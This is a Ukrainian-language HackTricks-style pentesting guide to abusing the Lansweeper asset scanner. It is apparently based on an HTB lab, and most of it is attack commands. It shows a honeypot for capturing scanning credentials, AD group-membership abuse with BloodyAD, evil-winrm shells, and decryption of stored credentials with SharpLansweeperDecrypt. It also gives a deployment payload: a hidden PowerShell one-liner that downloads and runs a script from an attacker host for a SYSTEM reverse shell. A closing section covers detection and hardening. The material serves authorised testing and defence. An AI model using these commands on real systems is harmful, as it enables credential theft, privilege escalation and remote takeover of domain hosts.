# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Зловживання Lansweeper: викрадення облікових даних, розшифрування секретів і віддалене виконання коду під час розгортання (RCE)

{{#include ../../banners/hacktricks-training.md}}

Lansweeper — це платформа для виявлення й інвентаризації ІТ-активів, яку зазвичай розгортають у Windows та інтегрують з Active Directory. Облікові дані, налаштовані в Lansweeper, використовуються його механізмами сканування для автентифікації на активах за допомогою таких протоколів, як SSH, SMB/WMI і WinRM. Через неправильні налаштування часто стає можливим:

- Перехоплення облікових даних шляхом перенаправлення цілі сканування на хост під контролем зловмисника (пастку)
- Зловживання ACL Active Directory, доступними через групи, пов’язані з Lansweeper, для отримання віддаленого доступу
- Розшифрування на хості секретів, налаштованих у Lansweeper (рядків підключення та збережених облікових даних для сканування)
- Виконання коду на керованих кінцевих пристроях за допомогою функції розгортання (часто від імені SYSTEM)

На цій сторінці наведено практичні сценарії дій зловмисника та команди для зловживання цими можливостями під час тестувань.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Викрадення облікових даних для сканування за допомогою пастки (приклад із SSH)

Ідея: створіть ціль сканування, яка вказуватиме на ваш хост, і зіставте з нею наявні облікові дані для сканування. Під час запуску сканування Lansweeper спробує автентифікуватися за допомогою цих облікових даних, а ваша пастка перехопить їх.<sup>[[1]](#references)</sup>

Огляд кроків (вебінтерфейс):
- Сканування → Цілі сканування → Додати ціль сканування
  - Тип: діапазон IP-адрес (або одна IP-адреса) = ваша IP-адреса VPN
  - Налаштуйте доступний порт SSH (наприклад, 2022, якщо порт 22 заблоковано)
  - Вимкніть розклад і заплануйте запуск вручну
- Сканування → Облікові дані для сканування → переконайтеся, що є облікові дані Linux/SSH; зіставте їх із новою ціллю (за потреби ввімкніть усі)
- Натисніть «Сканувати зараз» для цієї цілі
- Запустіть SSH-пастку та отримайте ім’я користувача й пароль, які намагалися використати

Приклад із sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Перевірте перехоплені облікові дані на службах контролера домену:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Примітки
- Інші протоколи не працюють так само: SMB- або WinRM-слухач зазвичай отримує відповідь на виклик NTLM, а не пароль у відкритому вигляді. Можливість зламати її або використати для ретрансляції залежить від узгоджених засобів захисту протоколу; див. [отруєння мережі та атаки з ретрансляцією](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Автентифікація SSH за паролем зазвичай є найпростішим випадком отримання даних у відкритому вигляді.
- Автентифікація SSH за відкритим ключем розкриває серверу ім’я користувача та відбиток відкритого ключа, **але не** закритий ключ чи його парольну фразу. Облікові дані, пов’язані з ключем, слід діставати зі зламаного сервера Lansweeper, а не сподіватися, що пастка їх розкриє.<sup>[[2]](#references)</sup>
- Багато сканерів ідентифікують себе за унікальними банерами клієнта (наприклад, RebexSSH) і намагаються виконувати нешкідливі команди (uname, whoami тощо).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Порядок вибору облікових даних має значення

Під час повторного сканування Lansweeper спочатку повторно використовує облікові дані, які востаннє спрацювали для цього ресурсу, потім — явно призначені облікові дані у встановленому для них порядку й нарешті — глобальні облікові дані того самого типу. Тому honeypot, який приймає першу автентифікацію за паролем, зазвичай не побачить наступних облікових даних для резервної спроби; під час авторизованої перевірки шляху використання облікових даних журналюйте спроби й відхиляйте їх, якщо мета — перевірити повну послідовність резервних спроб.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Зловживання ACL в AD: отримання віддаленого доступу шляхом додавання себе до групи адміністраторів застосунку

Використайте BloodHound, щоб перелічити ефективні права скомпрометованого облікового запису. Часто виявляється група, специфічна для сканера або застосунку (наприклад, «Lansweeper Discovery»), яка має право GenericAll на привілейовану групу (наприклад, «Lansweeper Admins»). Якщо привілейована група також входить до групи «Remote Management Users», WinRM стане доступним, щойно ми додамо себе до неї.<sup>[[1]](#references)[[5]](#references)</sup>

Приклади збору даних:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Використання BloodyAD для експлуатації GenericAll для групи (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Потім відкрийте інтерактивну оболонку:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Порада: операції Kerberos чутливі до часу. Якщо з’являється помилка KRB_AP_ERR_SKEW, спершу синхронізуйте час із DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Розшифрування секретів, налаштованих у Lansweeper, на хості

На сервері Lansweeper сайт ASP.NET зазвичай зберігає зашифрований рядок підключення та симетричний ключ, який використовує застосунок. Маючи відповідний локальний доступ, можна розшифрувати рядок підключення до БД, а потім отримати збережені облікові дані для сканування.<sup>[[1]](#references)</sup>

Типові розташування:
- Конфігурація вебсайту: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Ключ застосунку: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Використайте SharpLansweeperDecrypt, щоб автоматизувати розшифрування та вивантаження збережених облікових даних. Без аргументів поточний виконуваний файл розшифровує `web.config`, підключається до бази даних і вивантажує всі налаштовані облікові дані для сканування; `-e` також підтримує автономне/ручне розшифрування, якщо зашифроване значення та файл ключа вже доступні:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Очікуваний результат містить дані для підключення до БД і незашифровані облікові дані для сканування, наприклад облікові записи Windows і Linux, що використовуються в усій інфраструктурі. Часто вони мають підвищені локальні права на доменних хостах:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Використайте відновлені облікові дані Windows для сканування, щоб отримати привілейований доступ:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Розгортання Lansweeper → віддалене виконання коду з правами SYSTEM

Як учасник групи «Lansweeper Admins» ви отримуєте доступ до розділів Deployment і Configuration у вебінтерфейсі. У розділі Deployment → Deployment packages можна створювати пакети, які виконують довільні команди на цільових активах. Lansweeper використовує облікові дані адміністратора для сканування, щоб отримати доступ до планувальника завдань цільового комп’ютера та `C$`, а потім створює завдання для розгортання. Якщо в пакеті вибрано режим запуску **System Account** , корисне навантаження виконується від імені `NT AUTHORITY\SYSTEM`; в інших режимах запуску можуть використовуватися зіставлені облікові дані для сканування або обліковий запис поточного користувача, тому перевіряйте вибраний режим, а не припускайте, що використовується SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Основні кроки:
- Створіть пакет Deployment, який виконує однорядкову команду PowerShell або cmd (зворотна оболонка, додавання користувача тощо).
- Виберіть потрібний актив (наприклад, контролер домену/хост, на якому запущено Lansweeper) і натисніть Deploy/Run now.
- Отримайте зворотну оболонку з правами SYSTEM.

Приклади корисного навантаження (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

ОПЕРАЦІЙНА БЕЗПЕКА
- Дії з розгортання створюють багато шуму та залишають записи в журналах Lansweeper і Windows. Використовуйте їх обачно.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Артефакти розгортання та ще одне місце витоку облікових даних

Сканер записує виконуваний файл розгортання в `C:\Windows\LSDeployment` через `C$`. Файли пакетів зазвичай зчитуються з `DefaultPackageShare$`, який відповідає каталогу `C:\Program Files (x86)\Lansweeper\PackageShare`, або зі спільного ресурсу пакетів для певного діапазону IP-адрес. Важливо: у документації Lansweeper зазначено, що облікові дані спільного ресурсу пакетів зберігаються **у реєстрі кожного комп’ютера, на який виконується розгортання, у формі, що допускає зворотне розшифрування**. Вважайте скомпрометовану керовану кінцеву точку потенційним місцем розкриття облікового запису цього спільного ресурсу; під час відновлення історії дій Lansweeper перевірте каталог розгортання, історію запланованих завдань і налаштовані спільні ресурси пакетів.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Виявлення та посилення захисту

- Обмежте або вимкніть анонімне перерахування SMB. Відстежуйте циклічний перебір RID і аномальний доступ до спільних ресурсів Lansweeper.
- Контроль вихідного трафіку: блокуйте або суворо обмежуйте вихідні підключення SSH/SMB/WinRM із вузлів сканера. Сповіщайте про нестандартні порти (наприклад, 2022) і незвичні банери клієнта, як-от Rebex.
- Захистіть `Website\\web.config` і `Key\\Encryption.txt`. Зберігайте секрети у зовнішньому сховищі та змінюйте їх у разі розкриття. За можливості використовуйте облікові записи служб із мінімальними привілеями та gMSA.
- Моніторинг AD: налаштуйте сповіщення про зміни в групах, пов’язаних із Lansweeper (наприклад, «Lansweeper Admins», «Remote Management Users»), а також про зміни ACL, які надають дозвіл GenericAll або Write на членство в привілейованих групах.
- Перевіряйте створення, зміну та виконання пакетів Deployment і зіставляйте появу нових віддалених запланованих завдань із записами в `C:\Windows\LSDeployment`; налаштуйте сповіщення про пакети, що запускають `cmd.exe`/`powershell.exe` або встановлюють несподівані вихідні з’єднання.
- Надавайте обліковим даним спільного ресурсу пакетів лише дозвіл **Read & Execute** і ніколи не використовуйте їх повторно для адміністрування. Якщо це практично, надавайте перевагу інвентаризації на основі агентів: коли всі комп’ютери скануються агентом, а модуль розгортання не використовується, Lansweeper не потребує збереження облікових даних для сканування комп’ютерів.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Пов’язані теми
- [Перелік SMB/LSA/SAMR і циклічний перебір RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Автентифікація Kerberos і врахування розбіжності годинників](kerberos-authentication.md)
- [Аналіз шляхів у BloodHound](bloodhound.md)
- [Використання WinRM і латеральне переміщення](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Джерела
- [1] [HTB: Sweep — зловживання скануванням Lansweeper, ACL в AD і секретами для захоплення контролера домену (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH-пастка)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Створення облікових даних для сканування та зіставлення — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Вимоги до розгортання — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
